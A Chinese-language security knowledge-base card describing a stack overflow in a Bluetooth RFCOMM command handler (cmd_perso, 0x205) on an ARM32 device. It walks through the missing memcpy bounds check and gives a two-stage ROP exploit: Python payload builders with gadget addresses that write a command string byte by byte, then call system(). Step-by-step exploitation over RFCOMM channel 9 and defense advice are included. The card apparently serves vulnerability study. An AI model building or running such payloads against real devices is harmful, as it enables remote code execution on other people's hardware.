---
id: binary-pwn-stack-arm32-rfcomm-cmd-perso-memcpy-rop-strb-system
title: 蓝牙 RFCOMM cmd_perso(0x205) 命令解析栈溢出：wpp_unpack_perso 对 262 字节结构多次 memcpy 无边界检查覆盖栈上 fp/lr；单字段限 0xFF，ARM32 ROP 分两段——strb 写内存 gadget 每轮写 3 字节拼命令串，再借 fp 相对 gadget 调 system()
type: scenario
domain: binary
path: binary/pwn/stack
technique: arm32-rfcomm-cmd-perso-memcpy-rop-strb-write-system
tags:
- binary
- pwn
- arm32
- rop
- stack-overflow
- rfcomm
- memcpy
- cmd-perso
- system
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1506
  verified_at: '2026-12-22T05:07:30+08:00'
  notes: 已对照原文 cmd_perso 反汇编段核对：fcn.0x3ce4c 调 wpp_init_perso/wpp_unpack_arg/wpp_unpack_perso、262 字节结构 memcpy 无边界检查覆盖 fp/lr、字段上限 0xFF、gadget 0xe840/0xe804/0xe800/0x3cf10/0x403d4 与两段 payload、fp=cmd_address+0x214 调 system 均与原文反汇编文本一致；卡内无厂商/型号/FCC ID/域名/作者名；6 张外链图未落盘，卡未依赖图片独有细节；dedup 全为 new；未本地复现。
url: /docs/binary/pwn/stack/binary-pwn-stack-arm32-rfcomm-cmd-perso-memcpy-rop-strb-system/
draft: false
kb_aliases:
- cmd_perso 栈溢出
- RFCOMM 缓冲区溢出 ARM ROP
- strb r3 [r4] 写内存 ROP
- 3 字节写 gadget 拼命令串
- fp 相对 system gadget
- wpp_unpack_perso memcpy 溢出
- pop r3 lr pop r4 pc write mem
---

## 一句话结论

设备蓝牙 RFCOMM 协议中 command_id `0x205`（原文称 `cmd_perso`，可读写配置数据/U-Boot 环境变量）的处理函数 `fcn.0x3ce4c` 先 `wpp_init_perso` 初始化 262 字节栈结构，再由 `wpp_unpack_arg` → `wpp_unpack_perso` 按参数字段多次 `memcpy` 填充，全程无边界检查，超长字段可直接覆盖栈上保存的 fp/lr。由于可用 gadget 少且每个字段最大 0xFF 字节，原文用两段 ARM32 ROP：① `pop {r3, lr}`（0xe840）+ `pop {r4, pc}`（0xe804）+ `strb r3, [r4]`（0xe800）组成“每轮写 3 字节到任意地址”的写内存链，多轮把 shell 命令串拼到已知可写地址；② 用 `sub r3, fp, 0x214; mov r0, r3; bl system`（0x403d4），令 `fp = cmd_address + 0x214` 即执行 `system(cmd)`。原文经 RFCOMM channel 9 远程触发，作者称 2017-03 起固件已修复。

## 原理

- 触发入口：蓝牙 RFCOMM（channel 9）收包 → 按包结构解出 header（`packet_size`/`protocol_version`/`command_id`/`arguments_size`）与 arguments（`argument_id`/`argument_size`/`argument_data`）→ command_id `0x205` 分派到 `fcn.0x3ce4c`。
- 处理函数开头（原文反汇编，ARM/Thumb 混合，`fp` 即 r11）：
  - `push {fp, lr}; add fp, sp, 4; sub sp, sp, 0x120`（栈上留 0x120 字节局部区）
  - `sub r3, fp, 0x10c; mov r0, r3; bl wpp_init_perso`（初始化 262 字节结构）
  - `ldr r3, [fp-local_118h]; lsl r3, r3, 0x10; lsr r2, r3, 0x10`（`arguments_size` 截成 16 位）
  - `sub r1, fp, 0x10c`（结构指针）、`ldr r3, [0x3cf14]`（`wpp_unpack_perso` 函数指针压栈）、`ldr r1, [fp-local_114h]`（参数数据指针）、`ldr r3, [0x3cf18]`（=0x205）、`bl wpp_unpack_arg`
- `wpp_unpack_arg` 把 `wpp_init_perso` 初始化的 262 字节结构指针和 `wpp_unpack_perso` 回调传给参数解析；`wpp_unpack_perso` 根据 `cmd_perso` 载荷里的 `action_id`（读/写变量、重置用户设置）与 fields（变量名/值）多次 `memcpy` 填充该 262 字节结构，**不做长度校验**。载荷字段超过结构边界时就写穿到栈上，覆盖保存的 fp 与 lr。
- `cmd_perso` 参数结构（Kaitai 描述）：`action_id` 选择动作，`fields` 提供变量名/值——字段内容完全由攻击者控制。
- 利用约束：二进制中可用的 ROP gadget 很少；每个字段长度上限 0xFF，单字段放不下完整 ROP 链。因此原文把利用拆成两段：先在已知可写地址（`__bss_start__` 附近）把命令字符串“拼”出来；再用第二段 payload 调 `system()`。
- 写内存链 gadget（原文）：
  - “set R3”：`0xe840: pop {r3, lr}; b 0xe798`（0xe798 起的代码路径最终 `bxeq lr` 返回），把栈上下一个 dword 装入 r3 后返回；
  - “set R4”：`0xe804: pop {r4, pc}`；
  - “write mem”：`0xe800: strb r3, [r4]; pop {r4, pc}`，把 r3 低字节写入 r4 指向的地址；
  - 恢复：`0x3cf10: pop {fp, pc}`，链尾从栈里弹出 fp/pc 回到正常执行。
- 每轮 3 字节的 payload 布局（原文）：`setR3(values[0]) → setR4(address) → strb → setR4(address+1) → setR3(values[1]) → strb → setR4(address+2) → setR3(values[2]) → strb → 4×"\x42" → pop{fp,pc}`。每轮只靠 `strb` 写 3 个字节；重复发送即可把任意长度的 shell 命令写到固定地址。
- `system()` 链 gadget：`0x403d4: sub r3, fp, 0x214; mov r0, r3; bl system`。只要让 `fp = cmd_address + 0x214`，`r0` 正好等于命令串地址，随后 `bl system` 直接调用。第二段 payload 只有 `padding + fp + 0x403d4`。
- 为什么 fp 可控：溢出覆盖的是 `push {fp, lr}` 保存的旧 fp/lr（以及更高栈内容）。返回时 lr 弹进 pc（第一段用 0x3cf10 恢复、第二段用 0x403d4 触发），同时被覆盖的 fp 在后续帧里作为 `sub r3, fp, 0x214` 的基址——原文正是利用 fp 的相对偏移构造 r0，从而不需要把命令串放栈上（受 0xFF 字段限制也放不下）。

## 触发条件

- 设备蓝牙开启并在 RFCOMM channel 9 上暴露 `cmd_perso`（0x205）命令（原文：该命令可能不是给手机 App 用的，属内部命令）。
- 攻击者能连上该 RFCOMM 服务（已配对/可配对；原文用 Python AF_BLUETOOTH 连接 `(mac, 9)`）。
- 固件中 `wpp_unpack_perso` 对 `cmd_perso` 字段 `memcpy` 无边界检查（原文：2017-03 起已修复；原文未给具体受影响版本号）。
- 已知 gadget 地址与可写地址（与具体固件版本相关；原文用 SSH + gdbserver 调试确定）。

## 利用步骤

1. 抓包/反汇编还原 RFCOMM 包结构与命令分派（原文用 `libpairing.so`/`nm`，并抓 Android HCI 日志确认 channel 9）。
2. 定位 command_id `0x205`（cmd_perso）的处理函数 `fcn.0x3ce4c`，梳理 `wpp_init_perso` → `wpp_unpack_arg` → `wpp_unpack_perso` 调用链。
3. 用 gdbserver/反汇编确认溢出：payload 开头 `"A"*(0x47-4)` 为 padding（填满 262 字节结构到保存 fp 之前），随后 4 字节覆盖保存的 fp、再 4 字节覆盖返回地址。
4. 找 gadget：`pop {r3, lr}`（0xe840，跳到 0xe798 的 set-R3 路径）、`pop {r4, pc}`（0xe804）、`strb r3, [r4]; pop {r4, pc}`（0xe800）、`pop {fp, pc}`（0x3cf10）、`sub r3, fp, 0x214; mov r0, r3; bl system`（0x403d4）。
5. 第一段：按 3 字节/轮构造写内存 payload，把 `system` 参数（如 `cat /flag` 或起 shell 的命令）写到固定可写地址 `cmd_address`；字段长度限制 0xFF，单轮 payload 正好能装进一个 argument。
6. 第二段：发 `padding | fp=cmd_address+0x214 | 0x403d4` 的 payload，触发 `system(cmd)`。
7. 通过 `socket(AF_BLUETOOTH, SOCK_STREAM, BTPROTO_RFCOMM)` connect `(mac, 9)` 发送 `cmd_perso` 包（原文最终通过蓝牙 RFCOMM 完成远程代码执行）。

## PoC

原文给出的 payload 构造片段（Python，`pack = struct.pack`，小端）：

```python
# 第一段：写 3 字节到 address（values[0..2] 为待写字节）
payload  = b"A"*(0x47-4)              # Padding
payload += b"\x42" * 4                # Don't care

payload += b"\x40\xe8\x00\x00"        # Set R3 gadget (0xe840)
payload += pack("<I", values[0])      # R3 value
payload += b"\x04\xe8\x00\x00"        # Set R4 gadget (0xe804)
payload += pack("<I", address)        # R4 value
payload += b"\x00\xe8\x00\x00"        # Write mem gadget (0xe800: strb r3,[r4])
payload += pack("<I", address+1)      # R4 value
payload += b"\x40\xe8\x00\x00"        # Set R3 gadget
payload += pack("<I", values[1])      # R3 value
payload += b"\x00\xe8\x00\x00"        # Write mem gadget
payload += pack("<I", address+2)      # R4 value
payload += b"\x40\xe8\x00\x00"        # Set R3 gadget
payload += pack("<I", values[2])      # R3 value
payload += b"\x00\xe8\x00\x00"        # Write mem gadget
payload += b"\x42" * 4                # Don't care
payload += b"\x10\xcf\x03\x00"        # Resume normal execution (0x3cf10: pop {fp, pc})
```

```python
# 第二段：调 system(cmd_address)
fp = cmd_address + 0x214
payload  = b"A"*(0x47-4)              # padding
payload += pack("<I", fp)             # fp value
payload += b"\xd4\x03\x04\x00"        # system call gadget (0x403d4)
```

```text
0x0000e840   pop {r3, lr} ; b 0xe798       ; set R3
0x0000e804   pop {r4, pc}                   ; set R4
0x0000e800   strb r3, [r4] ; pop {r4, pc}   ; write mem
0x0003cf10   pop {fp, pc}                   ; resume normal execution
0x000403d4   sub r3, fp, 0x214 ; mov r0, r3 ; bl sym.imp.system
```

## 变体与关联

- 关联 [[iot-protocol-rfcomm-android-hci-snoop-replay]]：同一 RFCOMM 通道抓包与按包重放（前置，确认 channel 9 与包格式）。
- 关联 [[binary-pwn-rop-arm32-composed-gadget-r0-from-r7-blx-r3]]、[[binary-pwn-stack-arm32-snprintf-write-length-canary-leak-composed-gadget-system]]：同为 ARM32 用现成指令序列（组合 gadget）构造 r0 调 system 的 ROP。
- 关联 [[binary-pwn-stack-arm32-httpd-sprintf-local-string-pointer-overwrite-strncmp-ldrb-pc-control]]、[[binary-pwn-stack-arm32-r11-read-bss-pivot-shellcode]]：ARM32 栈溢出控制 pc 的其他利用形态。
- 关联 [[binary-pwn-stack-arm32-ret2win-backdoor-qemu]]：ARM32 溢出打后门的简化场景。
- 变体：字段长度限制宽松时可直接在栈上摆完整 ROP 链/ret2libc；本卡的“分段写内存 + fp 相对调 system”是短字段 + gadget 贫乏下的通用解法。
- 变体：写内存可用 `str r3, [r4]` 一次 4 字节；有 libc 基址时可直接 ret2libc；fp 相对 gadget 换成 `add r0, sp, #imm` 等也可让 r0 指向栈上字符串。

## 检测与防御

- 固件侧：`wpp_unpack_perso` 每次 `memcpy` 前校验字段长度与 262 字节结构剩余空间（按字段 max size 拒绝/截断），对 `argument_size` 也不只截 16 位而应严格校验。
- 编译加固：栈 canary、PIE/ASLR、FORTIFY_SOURCE，减少可直接跳 `system` 的 gadget。
- 协议/服务侧：RFCOMM 上敏感命令（`cmd_perso` 等配置读写）要认证授权，不要只靠蓝牙配对；禁用或限制非 App 使用的内部命令。
- 检测：蓝牙流量中 `cmd_perso` 字段异常超长/高频重放；设备崩溃转储（`/var/log/core`）、runsv 服务重启记录、0x205 命令审计日志。
- 修复节奏：原文称 2017-03 起固件已修复两个漏洞；产品应支持签名固件更新并及时推送。
